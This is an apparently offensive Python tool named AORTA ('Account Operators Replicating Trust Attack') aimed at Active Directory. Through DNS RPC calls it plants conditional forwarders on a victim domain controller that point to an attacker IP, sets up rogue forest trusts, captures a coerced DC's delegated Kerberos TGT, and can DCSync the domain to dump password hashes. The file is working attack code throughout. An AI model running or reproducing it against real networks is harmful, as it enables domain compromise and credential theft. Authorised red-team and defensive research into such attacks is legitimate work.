def deleteZone(dce, options, zone):
    req = DnssrvOperation2()
    req['dwClientVersion'] = DNS_CLIENT_VERSION_DOTNET
    req['dwSettingFlags'] = 0
    req['pwszServerName'] = options.rpcHost
    req['pszZone'] = zone
    req['dwContext'] = 0
    req['pszOperation'] = 'DeleteZone'
    req['dwTypeId'] = DNSSRV_TYPEID_NULL
    union = DNSSRV_RPC_UNION()
    union['tag'] = DNSSRV_TYPEID_NULL
    union['Null'] = NULL
    req['pData'] = union
    dce.request(req)


def enumerateZones(dce, options):
    req = DnssrvComplexOperation2()
    req['dwClientVersion'] = DNS_CLIENT_VERSION_DOTNET
    req['dwSettingFlags'] = 0
    req['pwszServerName'] = options.rpcHost
    req['pszZone'] = NULL
    req['pszOperation'] = 'EnumZones'
    req['dwTypeIn'] = DNSSRV_TYPEID_DWORD
    union = DNSSRV_RPC_UNION()
    union['tag'] = DNSSRV_TYPEID_DWORD
    union['Dword'] = 0xFFFFFFFF
    req['pDataIn'] = union
    resp = dce.request(req)
    return resp['ppDataOut']['ZoneList']['ZoneArray'] or []


class AortaForwarder:
    def __init__(self, options):
        self.__options = options
        self.__force = options.force
        self.__zone = options.realm
        self.__master = options.attacker_ip

    def create(self):
        logging.info('Creating conditional forwarder %s -> %s' % (self.__zone, self.__master))
        dce = dnsConnect(self.__options)
        try:
            self.__createForwarder(dce)
        finally:
            dce.disconnect()

    def list(self):
        dce = dnsConnect(self.__options)
        try:
            zones = enumerateZones(dce, self.__options)
            forwarders = [z for z in zones if int(z['ZoneType']) == DNS_ZONE_TYPE_FORWARDER]
            logging.info('Zones on %s: %d (forwarders: %d)' % (self.__options.rpcHost, len(zones), len(forwarders)))
            for z in forwarders:
                name = z['pszZoneName']
                logging.info('  %s (forwarder)' % (name.rstrip('\x00') if isinstance(name, str) else name))
        finally:
            dce.disconnect()

    def delete(self):
        logging.info('Deleting forwarder zone %s' % self.__zone)
        dce = dnsConnect(self.__options)
        try:
            try:
                deleteZone(dce, self.__options, self.__zone)
                logging.info('Zone deleted')
            except DCERPCException as exc:
                logging.error('Delete failed: %s' % exc)
        finally:
            dce.disconnect()

    def __createForwarder(self, dce):
        info = DNS_RPC_ZONE_CREATE_INFO_DOTNET()
        info['dwRpcStructureVersion'] = 1
        info['pszZoneName'] = self.__zone
        info['dwZoneType'] = DNS_ZONE_TYPE_FORWARDER
        info['fAllowUpdate'] = 0
        info['fAging'] = 0
        info['pszDataFile'] = NULL
        info['fDsIntegrated'] = 0
        info['fLoadExisting'] = 1
        info['pszAdmin'] = NULL
        masters = IP4_ARRAY()
        masters['AddrCount'] = 1
        masters['AddrArray'] = [ipToDword(self.__master)]
        info['aipMasters'] = masters
        info['aipSecondaries'] = NULL
        info['fSecureSecondaries'] = 0
        info['fNotifyLevel'] = 0
        info['dwTimeout'] = 5
        info['fRecurseAfterForwarding'] = 1
        info['dwDpFlags'] = 0
        info['pszDpFqdn'] = NULL
        info['dwReserved'] = b'\x00' * (32 * 4)

        union = DNSSRV_RPC_UNION()
        union['tag'] = DNSSRV_TYPEID_ZONE_CREATE_DOTNET
        union['ZoneCreate'] = info

        request = DnssrvOperation2()
        request['dwClientVersion'] = DNS_CLIENT_VERSION_DOTNET
        request['dwSettingFlags'] = 0
        request['pwszServerName'] = self.__options.rpcHost
        request['pszZone'] = NULL
        request['dwContext'] = 0
        request['pszOperation'] = 'ZoneCreate'
        request['dwTypeId'] = DNSSRV_TYPEID_ZONE_CREATE_DOTNET
        request['pData'] = union

        try:
            dce.request(request)
        except DCERPCException as exc:
            code = getattr(exc, 'error_code', None)
            code = code & 0xFFFFFFFF if code else None
            if code == DNS_ERROR_ZONE_ALREADY_EXISTS:
                if not self.__force:
                    logging.error('A zone for %s already exists (use -force to replace it)' % self.__zone)
                    return
                logging.info('Zone exists; -force given, deleting %s and recreating' % self.__zone)
                try:
                    deleteZone(dce, self.__options, self.__zone)
                except DCERPCException as delExc:
                    logging.error('Force-delete failed: %s' % delExc)
                    return
                try:
                    dce.request(request)
                except DCERPCException as recExc:
                    logging.error('Recreate failed: %s' % recExc)
                    return
            elif code == W_E_ACCESS_DENIED:
                logging.error('Access denied - is the account in DnsAdmins?')
                return
            else:
                logging.error('ZoneCreate failed: %s' % exc)
                return
        logging.info('Conditional forwarder created: %s -> %s' % (self.__zone, self.__master))


def main():
    print(version.BANNER)

    parser = argparse.ArgumentParser(add_help=True, description='AORTA - Account Operators Replicating Trust Attack. '
                                                                'Sets up the victim-side trust and DNS forwarder and runs '
                                                                'the attacker-side forest-root responder that captures a '
                                                                "coerced DC's delegated TGT.")
    parser.add_argument('target', action='store', metavar='victimDcIp', help='IP address of the victim DC')
    parser.add_argument('-action', choices=['listen', 'trust', 'trust-list', 'trust-delete', 'dns', 'dns-list', 'dns-delete'],
                        nargs='?', default='listen',
                        help='listen: run the rogue DC responder (default); trust/dns: create the forest trust / conditional '
                             'forwarder; trust-list/dns-list: enumerate them; trust-delete/dns-delete: remove them')
    parser.add_argument('-realm', action='store', required=True, help='attacker Kerberos realm / DNS domain (the rogue '
                                                                      'forest; the forwarded zone for -action dns)')
    parser.add_argument('-victim-realm', action='store', required=True, help='victim Kerberos realm (trust key salt for '
                                                                            '-action listen; authentication domain for trust/dns)')
    parser.add_argument('-attacker-ip', action='store', metavar='ip address',
                        help='attacker IP: bound and advertised as the rogue DC (listen); forwarder master (dns)')
    parser.add_argument('-trust-password', action='store', metavar='password',
                        help='shared forest-trust password (listen and trust)')
    parser.add_argument('-sid', action='store', metavar='SID', help='attacker domain SID (trust create / trust-delete)')
    parser.add_argument('-force', action='store_true', help='on create, delete an existing trust/zone and recreate it')
    parser.add_argument('-attacker-dc', action='store', metavar='FQDN', help='rogue DC FQDN (default: dc01.<realm>)')
    parser.add_argument('-netbios', action='store', help='attacker NetBIOS domain name (default: first realm label)')
    parser.add_argument('-victim-dc', action='store', metavar='FQDN',
                        help='victim DC FQDN (listen: secretsdump target; trust/dns: Kerberos SPN host)')

    group = parser.add_argument_group('dumping')
    group.add_argument('-dump', action='store_true', help='on capture, DCSync the victim domain in-process with the captured ticket')
    group.add_argument('-outputfile', action='store', help='base output filename for the dumped hashes')

    group = parser.add_argument_group('authentication (trust and dns)')
    group.add_argument('-u', dest='username', action='store', metavar='username', help='victim account username')
    group.add_argument('-p', dest='password', action='store', metavar='password', help='victim account password')
    group.add_argument('-hashes', action='store', metavar='LMHASH:NTHASH', help='NTLM hashes, format is LMHASH:NTHASH')
    group.add_argument('-no-pass', dest='no_pass', action='store_true', help="don't ask for password (useful for -k)")
    group.add_argument('-k', action='store_true', help='use Kerberos authentication; grabs credentials from ccache '
                                                       '(KRB5CCNAME) if -p/-hashes/-aesKey are not given')
    group.add_argument('-aesKey', action='store', metavar='hex key', help='AES key for Kerberos authentication (128 or 256 bits)')

    group = parser.add_argument_group('output')
    group.add_argument('-ts', action='store_true', help='adds timestamp to every logging output')
    group.add_argument('-debug', action='store_true', help='turn DEBUG output ON')

    if len(sys.argv) == 1:
        parser.print_help()
        sys.exit(1)

    options = parser.parse_args()
    logger.init(options.ts, options.debug)

    try:
        if ipaddress.ip_address(options.target).version != 4:
            raise ValueError
    except ValueError:
        logging.error('target: invalid IPv4 address %r' % options.target)
        sys.exit(1)

    doKerberos = options.k or options.aesKey is not None
    options.kdc = options.victim_dc if options.victim_dc else options.target
    options.rpcHost = options.victim_dc if (doKerberos and options.victim_dc) else options.target

    if options.action != 'listen':
        if options.username is None:
            logging.error('-u is required for -action %s' % options.action)
            sys.exit(1)
        if not (options.password or options.hashes or options.k or options.aesKey or options.no_pass):
            logging.error('provide credentials for -action %s (-p / -hashes / -k / -aesKey / -no-pass)' % options.action)
            sys.exit(1)
        if doKerberos and options.victim_dc is None:
            logging.warning('Kerberos needs the DC FQDN for the SPN; pass -victim-dc <FQDN> (resolvable, e.g. via /etc/hosts)')

    try:
        if options.action == 'listen':
            if options.attacker_ip is None or options.trust_password is None:
                logging.error('-action listen requires -attacker-ip and -trust-password')
                sys.exit(1)
            realm = options.realm.lower().rstrip('.')
            if options.attacker_dc and not options.attacker_dc.lower().rstrip('.').endswith('.' + realm):
                logging.error('-attacker-dc must be inside realm %s' % realm)
                sys.exit(1)
            try:
                if ipaddress.ip_address(options.attacker_ip).version != 4:
                    raise ValueError
            except ValueError:
                logging.error('-attacker-ip: invalid IPv4 address %r' % options.attacker_ip)
                sys.exit(1)
            if options.target == options.attacker_ip:
                logging.error('target must be the victim DC IP, not your own address')
                sys.exit(1)
            AORTA(options.target, options).run()
        elif options.action == 'trust':
            if options.trust_password is None or options.sid is None:
                logging.error('-action trust requires -trust-password and -sid')
                sys.exit(1)
            AortaTrust(options).create()
        elif options.action == 'trust-list':
            AortaTrust(options).list()
        elif options.action == 'trust-delete':
            if options.sid is None:
                logging.error('-action trust-delete requires -sid')
                sys.exit(1)
            AortaTrust(options).delete()
        elif options.action == 'dns':
            if options.attacker_ip is None:
                logging.error('-action dns requires -attacker-ip (the forwarder master)')
                sys.exit(1)
            AortaForwarder(options).create()
        elif options.action == 'dns-list':
            AortaForwarder(options).list()
        elif options.action == 'dns-delete':
            AortaForwarder(options).delete()
    except Exception as exc:
        if logging.getLogger().level == logging.DEBUG:
            import traceback
            traceback.print_exc()
        logging.error(str(exc))


if __name__ == '__main__':
    main()
